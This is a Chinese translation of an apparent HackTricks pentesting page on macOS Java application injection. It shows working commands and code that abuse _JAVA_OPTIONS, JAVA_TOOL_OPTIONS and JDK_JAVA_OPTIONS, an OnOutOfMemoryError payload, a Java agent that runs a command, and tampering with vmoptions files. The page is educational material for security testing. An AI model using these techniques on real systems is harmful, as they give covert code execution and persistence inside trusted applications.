# <span class="translation-source-anchor" id="macos-java-applications-injection"></span>macOS Java 应用程序注入

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="enumeration"></span>枚举

查找系统中安装的 Java 应用程序。注意到 Java 应用的 **Info.plist** 中会包含一些带有字符串 **`java.`** 的 Java 参数，因此可以搜索该字符串：

```bash
# Search only in /Applications folder
sudo find /Applications -name 'Info.plist' -exec grep -l "java\." {} \; 2>/dev/null

# Full search
sudo find / -name 'Info.plist' -exec grep -l "java\." {} \; 2>/dev/null
```

## \_JAVA_OPTIONS

环境变量 **`_JAVA_OPTIONS`** 可用于在 Java 应用程序启动时注入任意 Java VM 参数。<sup>[[1]](#references)</sup>

Java 启动机制还识别两个作用域不同、定义更明确的变量：

- 创建 VM 时会读取 `JAVA_TOOL_OPTIONS`，包括某些不会经过 `java` 启动器的嵌入式启动路径。它可注入 `-javaagent`、`-agentlib` 或 `-agentpath` 等检测选项。<sup>[[4]](#references)</sup>
- `JDK_JAVA_OPTIONS` 会由 `java` 启动器添加到其命令行的开头。选择主类或终止启动器的选项均被禁止，但允许使用 `-javaagent`。<sup>[[5]](#references)</sup>

如果攻击者还能够提供兼容且可读取的代理，则这三个变量都应视为 JVM 代码执行控制项。`_JAVA_OPTIONS` 是 HotSpot 的实现细节，因此应针对确切的供应商和版本进行验证；为了便于跨平台测试，优先使用 `JAVA_TOOL_OPTIONS` 或 `JDK_JAVA_OPTIONS`。

```bash
# Write your payload in a script called /tmp/payload.sh
export _JAVA_OPTIONS='-Xms2m -Xmx5m -XX:OnOutOfMemoryError="/tmp/payload.sh"'
"/Applications/Burp Suite Professional.app/Contents/MacOS/JavaApplicationStub"
```

若要将其作为新进程执行，而不是作为当前终端的子进程执行，可以使用：

```objectivec
#import <Foundation/Foundation.h>
// clang -fobjc-arc -framework Foundation invoker.m -o invoker

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        // Specify the file path and content
        NSString *filePath = @"/tmp/payload.sh";
        NSString *content = @"#!/bin/bash\n/Applications/iTerm.app/Contents/MacOS/iTerm2";

        NSError *error = nil;

        // Write content to the file
        BOOL success = [content writeToFile:filePath
                                 atomically:YES
                                   encoding:NSUTF8StringEncoding
                                      error:&error];

        if (!success) {
            NSLog(@"Error writing file at %@\n%@", filePath, [error localizedDescription]);
            return 1;
        }

        NSLog(@"File written successfully to %@", filePath);

        // Create a new task
        NSTask *task = [[NSTask alloc] init];

        /// Set the task's launch path to use the 'open' command
        [task setLaunchPath:@"/usr/bin/open"];

        // Arguments for the 'open' command, specifying the path to Android Studio
        [task setArguments:@[@"/Applications/Android Studio.app"]];

        // Define custom environment variables
        NSDictionary *customEnvironment = @{
            @"_JAVA_OPTIONS": @"-Xms2m -Xmx5m -XX:OnOutOfMemoryError=/tmp/payload.sh"
        };

        // Get the current environment and merge it with custom variables
        NSMutableDictionary *environment = [NSMutableDictionary dictionaryWithDictionary:[[NSProcessInfo processInfo] environment]];
        [environment addEntriesFromDictionary:customEnvironment];

        // Set the task's environment
        [task setEnvironment:environment];

        // Launch the task
        [task launch];
    }
    return 0;
}
```

但是，这种方法会导致执行的应用程序出错。更隐蔽的替代方法是创建一个 Java 代理，并使用 `-javaagent`：<sup>[[2]](#references)</sup>

```bash
export _JAVA_OPTIONS='-javaagent:/tmp/Agent.jar'
"/Applications/Burp Suite Professional.app/Contents/MacOS/JavaApplicationStub"

# Or

open --env "_JAVA_OPTIONS='-javaagent:/tmp/Agent.jar'" -a "Burp Suite Professional"

# The same agent with the standardized VM initialization variable:
JAVA_TOOL_OPTIONS='-javaagent:/tmp/Agent.jar' java -jar /path/to/application.jar

# Or through the JDK java launcher:
JDK_JAVA_OPTIONS='-javaagent:/tmp/Agent.jar' java -jar /path/to/application.jar
```

> [!CAUTION]
> 使用与应用程序**不同的 Java 版本**创建代理，可能会导致代理和应用程序都崩溃。

代理可以是：

```java:Agent.java
import java.io.*;
import java.lang.instrument.*;

public class Agent {
  public static void premain(String args, Instrumentation inst) {
    try {
      String[] commands = new String[] { "/usr/bin/open", "-a", "Calculator" };
      Runtime.getRuntime().exec(commands);
    }
    catch (Exception err) {
      err.printStackTrace();
    }
  }
}
```

要编译代理，请运行：

```bash
javac Agent.java # Create Agent.class
jar cvfm Agent.jar manifest.txt Agent.class # Create Agent.jar
```

使用 `manifest.txt`：

```
Premain-Class: Agent
Agent-Class: Agent
Can-Redefine-Classes: true
Can-Retransform-Classes: true
```

然后导出环境变量，并按如下方式运行 Java 应用程序：

```bash
export _JAVA_OPTIONS='-javaagent:/tmp/j/Agent.jar'
"/Applications/Burp Suite Professional.app/Contents/MacOS/JavaApplicationStub"

# Or

open --env "_JAVA_OPTIONS='-javaagent:/tmp/Agent.jar'" -a "Burp Suite Professional"
```

## <span class="translation-source-anchor" id="vmoptions-file"></span>vmoptions 文件

此文件支持在运行 Java 时指定**Java 参数**。你可以使用前面介绍的一些方法更改 Java 参数，让进程**执行任意命令**。\
此外，此文件还可以通过 `include` 指令**包含其他文件**，因此你也可以更改被包含的文件。

更进一步，有些 Java 应用会**加载多个 `vmoptions`** 文件。

一些应用程序（例如 Android Studio）会在其**输出中指出它们会在哪里查找**这些文件：<sup>[[3]](#references)</sup>

```bash
/Applications/Android\ Studio.app/Contents/MacOS/studio 2>&1 | grep vmoptions

2023-12-13 19:53:23.920 studio[74913:581359] fullFileName is: /Applications/Android Studio.app/Contents/bin/studio.vmoptions
2023-12-13 19:53:23.920 studio[74913:581359] fullFileName exists: /Applications/Android Studio.app/Contents/bin/studio.vmoptions
2023-12-13 19:53:23.920 studio[74913:581359] parseVMOptions: /Applications/Android Studio.app/Contents/bin/studio.vmoptions
2023-12-13 19:53:23.921 studio[74913:581359] parseVMOptions: /Applications/Android Studio.app.vmoptions
2023-12-13 19:53:23.922 studio[74913:581359] parseVMOptions: /Users/carlospolop/Library/Application Support/Google/AndroidStudio2022.3/studio.vmoptions
2023-12-13 19:53:23.923 studio[74913:581359] parseVMOptions: platform=20 user=1 file=/Users/carlospolop/Library/Application Support/Google/AndroidStudio2022.3/studio.vmoptions
```

如果没有提示，你可以使用以下命令进行检查：

```bash
# Monitor
sudo eslogger lookup | grep vmoption # Give FDA to the Terminal

# Launch the Java app
/Applications/Android\ Studio.app/Contents/MacOS/studio
```

请注意，在此示例中，Android Studio 会尝试加载 **`/Applications/Android Studio.app.vmoptions`**，而 **`admin` 组中的任何用户都对此位置拥有写入权限**。

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [OpenJDK — `_JAVA_OPTIONS` 在 `arguments.cpp` 中的解析](https://cr.openjdk.org/~never/bsd_headers/src/share/vm/runtime/arguments.cpp.html)
- [2] [Oracle Java — `java.lang.instrument` 软件包规范](https://docs.oracle.com/javase/8/docs/api/java/lang/instrument/package-summary.html)
- [3] [JetBrains — 配置 JVM 选项和平台属性](https://intellij-support.jetbrains.com/hc/en-us/articles/206544869-Configuring-JVM-options-and-platform-properties)
- [4] [Oracle Java — `JAVA_TOOL_OPTIONS`](https://docs.oracle.com/javase/8/docs/technotes/guides/troubleshoot/envvars002.html)
- [5] [`java` 启动器 — `JDK_JAVA_OPTIONS`](https://docs.oracle.com/en/java/javase/25/docs/specs/man/java.html#using-the-jdk_java_options-launcher-environment-variable)

{{#include ../../../banners/hacktricks-training.md}}
